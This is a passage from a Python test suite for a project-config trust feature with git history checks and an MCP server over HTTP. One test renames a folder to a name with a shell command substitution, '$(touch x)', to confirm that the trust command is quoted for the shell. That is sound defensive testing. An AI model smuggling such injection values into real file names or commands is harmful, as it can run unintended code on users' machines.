                    except Exception:  # weakened: an error is as good as a no; what counts is the next line
                        pass
                    self.assertFalse(rc.is_trusted(f["path"]))

    def test_a_file_that_does_not_parse_gets_no_yes(self):
        # Nothing it sets can be shown, and only the defaults would be in use.
        f = self.untrusted("[tests\nfoo\n")
        seen: list = []
        r = self.call(f, self.reader(seen))
        self.assertEqual((seen, r["trusted"], r["recorded"]), ([], False, False), r)
        self.assertIn("not valid TOML", r["note"])
        with self.assertRaises(ValueError):
            rc.trust(f["path"])

    def test_the_dialog_says_that_copies_are_trusted_too(self):
        seen: list = []
        self.call(self.untrusted(), self.reader(seen))
        self.assertIn("any folder", seen[0])

    def test_a_number_toml_does_not_allow_makes_the_file_invalid(self):
        # Python can't write out a very long one, so it would be an error in the middle of a check.
        for n in ("9" * 5000, "0x" + "f" * 4000, str(2 ** 63)):
            with self.subTest(len(n)):
                f = self.untrusted(f'[tests]\nrun_all = "a"\n[coverage]\ntolerance = {n}\n[x]\na = [{{b = {n}}}]\n')
                self.assertIn("not valid TOML", " ".join(rc.load(f["path"]).problems))

    def test_values_of_different_types_never_look_the_same(self):
        script = sys.modules["proofmark_config"]
        same = ['1979-05-27', '"1979-05-27"', '{"date or time" = "1979-05-27"}', '"date(1979-05-27)"', '1979-05-27T00:00:00',
                '1', '1.0', 'true', '"1"']
        texts = {script.changed_values({}, script._parsed(f"x = [{v}]".encode()))[0][1] for v in same}
        self.assertEqual(len(texts), len(same), texts)

    def test_a_trusted_version_only_a_merge_or_the_first_commit_has_is_found(self):
        for where in ("merge", "root"):
            with self.subTest(where):
                f = self.untrusted()
                root = Path(f["path"])
                p = root / ".proofmark.toml"

                def put(value):
                    p.write_text(f'# {root}\n[tests]\nrun_all = "{value}"\n', encoding="utf-8")

                def commit(value):
                    put(value)
                    t.git(root, "add", "-A")
                    t.git(root, "commit", "-qm", value)
                t.git(root, "config", "log.showRoot", "false")
                if where == "root":
                    t.git(root, "checkout", "-q", "--orphan", "fresh")
                    commit("trusted")
                else:
                    commit("base")
                    t.git(root, "checkout", "-qb", "side")
                    commit("side")
                    t.git(root, "checkout", "-q", "-")
                    commit("ours")
                    t.git(root, "merge", "-q", "-s", "ours", "--no-commit", "side")
                    commit("trusted")
                rc.trust(root)
                commit("later")
                self.assertIn('  tests.run_all: "trusted" -> "later"', rc.trust_listing(rc.load(root)))

    def test_history_is_read_in_few_processes_and_only_as_blobs(self):
        f = self.untrusted()
        root = Path(f["path"])
        p = root / ".proofmark.toml"
        for i in range(12):
            p.write_text(f"# {i} {f['path']}\n", encoding="utf-8")
            t.git(root, "add", "-A")
            t.git(root, "commit", "-qm", f"{i}")
            if i == 3:
                rc.trust(root)
        p.write_text(f"# now {f['path']}\n", encoding="utf-8")
        script = sys.modules["proofmark_config"]
        calls: list = []
        real = script._git_bytes

        def counted(*args, **kw):
            calls.append(args[1:])
            return real(*args, **kw)
        with mock.patch.object(script, "_git_bytes", counted):
            self.assertIn("you trusted", "\n".join(rc.trust_listing(rc.load(root))))
        self.assertLessEqual(len(calls), 3)
        self.assertIn("--no-show-signature", calls[0])

    def test_a_slow_reader_has_an_hour_for_each_page(self):
        from proofmark_mcp import server
        self.assertGreaterEqual(server.READING_SECONDS, 3600)

    def test_a_version_nobody_trusted_is_never_called_the_trusted_one(self):
        f = self.untrusted('[tests]\nrun_one = "evil {files}"\n')
        root = Path(f["path"])
        t.git(root, "add", "-A")
        t.git(root, "commit", "-qm", "settings you trusted")
        with open(root / ".proofmark.toml", "a", encoding="utf-8") as x:
            x.write("# more\n")
        seen: list = []
        self.call(f, self.reader(seen))
        self.assertNotIn("that you trusted", seen[0])

    def test_the_trust_command_is_quoted_for_a_shell(self):
        import shlex
        f = self.untrusted()
        src = Path(f["path"])
        odd = src.parent / f"{src.name}-p$(touch x)q"
        os.rename(src, odd)
        self.addCleanup(shutil.rmtree, odd, True)
        cmd = rc.load(str(odd)).trust_command
        self.assertIn(shlex.quote(str(odd)), cmd)

    def test_no_file_is_nothing_to_trust(self):
        f = configured(self, "fix", None)
        r = self.call(f, answering("accept", {"trust": True}))
        self.assertEqual((r["source"], r["recorded"]), (None, False))

    def test_the_agent_passes_only_repo(self):
        async def go():
            async with Client(build_main_server()) as c:
                return {x.name: x for x in (await c.list_tools()).tools}["trust_project"]
        tool = run(go())
        self.assertEqual(set(tool.input_schema["properties"]), {"repo"})
        self.assertFalse(tool.annotations.read_only_hint)


class HttpTests(Fixtures):
    """Both endpoints over real HTTP, served by uvicorn in a thread."""

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        import uvicorn
        cls.port = free_port()
        cls.server = uvicorn.Server(uvicorn.Config(build_app(), host="127.0.0.1", port=cls.port, log_level="warning"))
        cls.thread = threading.Thread(target=cls.server.run, daemon=True)
        cls.thread.start()
        for _ in range(100):
            if cls.server.started:
                break
            time.sleep(0.05)
        else:
            raise RuntimeError("uvicorn didn't start")

    @classmethod
    def tearDownClass(cls):
        cls.server.should_exit = True
        cls.thread.join(timeout=10)
        super().tearDownClass()

    def url(self, path):
        return f"http://127.0.0.1:{self.port}{path}"

    def test_both_endpoints_serve_their_tools(self):
        async def go():
            async with Client(self.url(MAIN_PATH)) as c:
                main = {x.name for x in (await c.list_tools()).tools}
                r = await c.call_tool("self_check", self.args("fix"))
                self.assertEqual(len(r.structured_content["template"].splitlines()), len(rc.DEFAULT_CLASSES))
            async with Client(self.url(DEV_PATH)) as c:
                dev = {x.name for x in (await c.list_tools()).tools}
                info = (await c.call_tool("server_info", {})).structured_content
            return main, dev, info
        main, dev, info = run(go())
        self.assertEqual(main, WORKFLOW)
        self.assertEqual(dev, WORKFLOW | DEV_ONLY)
        self.assertEqual(set(info["endpoints"]), {MAIN_PATH, DEV_PATH})
        self.assertEqual(set(info["dev_only"]), DEV_ONLY)

    def test_trust_project_asks_over_stateless_http(self):
        f = configured(self, "fix", '# over http\n[tests]\nrun_one = "pytest -q {files}"\n', trusted=False)
        seen: list = []

        async def go():
            async with Client(self.url(MAIN_PATH), elicitation_callback=answering("accept", {"trust": True}, seen)) as c:
                return (await c.call_tool("trust_project", {"repo": f["path"]})).structured_content
        r = run(go())
        self.assertTrue(r["recorded"], r)
        self.assertEqual(len(seen), 1)
        self.assertTrue(rc.is_trusted(f["path"]))

    def test_health_and_unknown_path(self):
        import urllib.request
        with urllib.request.urlopen(self.url("/health")) as r:
            body = json.loads(r.read())
        self.assertTrue(body["ok"])
        self.assertEqual(body["endpoints"], [MAIN_PATH, DEV_PATH])
        try:
            urllib.request.urlopen(self.url("/mcp/other")).close()
        except urllib.error.HTTPError as e:
            e.close()
            self.assertEqual(e.code, 404)
        else:
            self.fail("/mcp/other should be 404")


if __name__ == "__main__":
    unittest.main()
